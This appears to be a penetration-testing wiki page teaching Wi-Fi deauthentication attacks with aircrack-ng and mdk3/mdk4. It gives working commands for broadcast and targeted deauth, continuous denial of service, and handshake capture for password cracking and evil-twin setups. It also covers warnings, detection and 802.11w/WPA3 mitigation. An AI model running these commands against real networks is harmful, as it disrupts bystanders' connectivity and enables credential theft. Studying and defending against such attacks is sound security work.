# Deauthentication Attacks

Part of the [Wireless Denial-of-Service Attacks](Readme.md) module — the classic technique for kicking clients off a Wi-Fi network to deny service or to force a four-way handshake capture.

## Overview

A **Deauthentication Attack** is a wireless network attack used to forcibly disconnect clients from a Wi-Fi network by sending forged deauthentication frames.

This attack exploits the fact that **802.11 management frames are not always protected**, allowing attackers to spoof devices and disrupt connections.

> **Warning:** Deauthentication is destructive and disrupts legitimate users. Only run it against networks and clients you are explicitly authorized to test.

---

## How It Works

- The attacker sends **deauthentication frames to the Access Point**, pretending to be the client

- The attacker also sends **deauthentication frames to the client**, pretending to be the Access Point

- The client is forced to disconnect and attempts to reconnect

- During reconnection, sensitive data such as a **WPA/WPA2 handshake** can be captured


A deauthentication frame is an 802.11 **management frame** with a reason code (for example, `7 — Class 3 frame received from nonassociated STA`). Because legacy 802.11 never authenticated these frames, the receiving station cannot tell a forged frame from a genuine one and honors it immediately. The frame's source address is simply spoofed to match the AP (BSSID) or the client (STA), so no association or key material is required to send it.

---

## Use Cases

- Capture WPA/WPA2 handshakes for password cracking

- Disconnect specific users (Denial of Service)

- Test wireless network resilience

- Assist in Evil Twin attacks


---

## Requirements

- Wireless adapter supporting:

    - Monitor mode

    - Packet injection

- Tools:

    - Aircrack-ng suite

- Target:

    - Active clients connected to the network


---

## Identify Target Network

```bash
airmon-ng start wlan0
```

```bash
airodump-ng wlan0mon
```

```bash
airodump-ng --channel <CH> --bssid <BSSID> wlan0mon
```

```bash
airodump-ng --channel 1 --bssid 50:D4:F7:C7:C1:4D wlan0mon
```

> **Tip:** Keep this `airodump-ng` capture running while you send the deauth in a second terminal — the `WPA handshake` banner appears in its top-right corner the moment a targeted client reconnects.

---

## Generic Syntax

```bash
aireplay-ng --deauth [count] -a [BSSID] [interface]
```

```bash
aireplay-ng --deauth [count] -a [BSSID] -c [client MAC] [interface]
```


---

## Deauthentication Attack Commands

- Deauthenticate All Clients

```bash
aireplay-ng --deauth 100 -a <BSSID> wlan0mon
```

```bash
aireplay-ng --deauth 0 -a <BSSID> wlan0mon
```

```bash
aireplay-ng --deauth 0 -a 50:D4:F7:C7:C1:4D wlan0mon
```

```bash
aireplay-ng -0 0 -a <BSSID> wlan0mon
```

- Deauthenticate a Specific Client

```bash
aireplay-ng --deauth 0 -a <BSSID> -c <CLIENT_MAC> wlan0mon
```

```bash
aireplay-ng -0 0 -a <BSSID> -c <CLIENT_MAC> wlan0mon
```

```bash
aireplay-ng -0 0 -a 50:D4:F7:C7:C1:4D -c 5E:99:CF:4B:85:5C wlan0mon
```

---

## Parameter Explanation

|Parameter|Description|
|---|---|
|`--deauth` / `-0`|Deauthentication attack mode|
|`count`|Number of packets (`0` = continuous attack)|
|`-a`|Access Point MAC address (BSSID)|
|`-c`|Target client MAC address|
|interface|Monitor mode interface (e.g., wlan0mon)|

---

## Alternative Tool: MDK3

> MDK3 can also perform deauthentication and stress testing. On current Kali releases MDK3's maintained successor is **mdk4** — substitute `mdk4` for `mdk3` if the older binary is unavailable.

- Deauthentication Mode

```bash
mdk3 wlan0mon d
```

- Targeted Attack Using BSSID List

```bash
mdk3 wlan0mon d -b bssid.txt
```

- mdk4 equivalent (broadcast deauth on a channel)

```bash
mdk4 wlan0mon d -c 1
```

---

## Best Practices

- **Prefer targeted deauth (`-c <CLIENT_MAC>`) over broadcast.** Hitting a single client is quieter, less disruptive to bystanders, and enough to force one handshake.

- **Send only a short burst when your goal is a handshake.** A few frames (e.g., `--deauth 5`) usually forces one reassociation; continuous `--deauth 0` is a DoS, not a capture technique.

- **Lock the adapter to the target channel** with `airodump-ng --channel` so channel hopping does not cause missed frames.

- **Confirm the capture before you stop.** Watch for the `WPA handshake` indicator in airodump-ng rather than assuming success.

- **Document scope and timing** — deauth is trivially detectable and its start/stop should be recorded for the engagement report.

---

## Limitations

- Does not directly reveal passwords

- Requires active clients for effective handshake capture

- May fail on networks using **802.11w (Protected Management Frames)**


---

## Security Considerations

### Detection (Blue Team)

- Deauth is a **noisy, easily detected** attack — a spike in deauthentication/disassociation management frames is a classic WIDS signature.
- Deploy Wireless Intrusion Detection Systems (WIDS) to alert on abnormal deauth volume or frames whose source MAC does not match legitimate AP behavior.
- Monitor for clients being repeatedly disconnected and forced to reassociate.

### Mitigation

- Enable **802.11w (Protected Management Frames)** so management frames are cryptographically protected and forged deauth frames are rejected.
- Use **WPA3**, which mandates PMF, wherever the hardware supports it.
- On modern Wi-Fi 6 hardware (see [Deauthentication-Attacks-Not-Working-on-AX5400-Wi-Fi-6-Router](Deauthentication-Attacks-Not-Working-on-AX5400-Wi-Fi-6-Router.md)) blanket deauth is often ineffective — plan a clientless alternative such as PMKID capture.

---

## Troubleshooting

| Symptom | Cause / Fix |
|---|---|
| `aireplay-ng` prints "No such BSSID available" | Adapter is on the wrong channel — lock it with `airodump-ng --channel <CH>` before injecting. |
| Deauth sent but client never disconnects | Target uses **802.11w (PMF)** / WPA3; forged frames are rejected. Try PMKID capture instead. |
| No handshake captured after deauth | No active client, deauth burst too short, or client roamed to another AP/band. Confirm the client is associated and repeat. |
| "Interface wlan0mon is not in monitor mode" | Enable monitor mode first: `airmon-ng start wlan0`. |
| Injection appears to do nothing | Adapter/driver lacks injection support — verify with `aireplay-ng --test wlan0mon`. |
| Frames sent but airodump shows nothing | `aireplay-ng` and `airodump-ng` are on different channels; run both against the same locked channel. |

---

## References

- [Aircrack-ng — Deauthentication](https://www.aircrack-ng.org/doku.php?id=deauthentication)
- [Aircrack-ng — aireplay-ng Documentation](https://www.aircrack-ng.org/doku.php?id=aireplay-ng)
- [IEEE 802.11w — Protected Management Frames](https://standards.ieee.org/ieee/802.11w/3717/)
- [mdk4 — GitHub Repository](https://github.com/aircrack-ng/mdk4)

---

## Notes

- This is a **noisy attack** and easily detectable

- Can disrupt legitimate users (DoS impact)

- Must only be performed on **authorized networks**

## Related
- [Aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md) — aireplay-ng injects deauth frames
- [Aireplay-ng](../WEP-Cracking-Techniques/Aireplay-ng.md) — the `--deauth` primitive used above
- [WPA-and-WPA2-Cracking](../WPA-WPA2-Cracking/WPA-and-WPA2-Cracking.md) — deauth forces handshake capture
- [Fake-Access-Point(Evil-Twin-Attack)](../Wireless-MITM-and-Rogue-Access-Points/Fake-Access-Point(Evil-Twin-Attack).md) — deauth drives clients to rogue AP
- [Wifiphisher](../Wireless-MITM-and-Rogue-Access-Points/Wifiphisher.md) — automates deauth plus phishing
- [Deauthentication-Attacks-Not-Working-on-AX5400-Wi-Fi-6-Router](Deauthentication-Attacks-Not-Working-on-AX5400-Wi-Fi-6-Router.md) — WPA3/PMF mitigates deauth
- [Wireless-DoS-Mitigation](Wireless-DoS-Mitigation.md) — 802.11w and detection controls that blunt deauth
- [Wireless Denial-of-Service Attacks](Readme.md) — module index

---
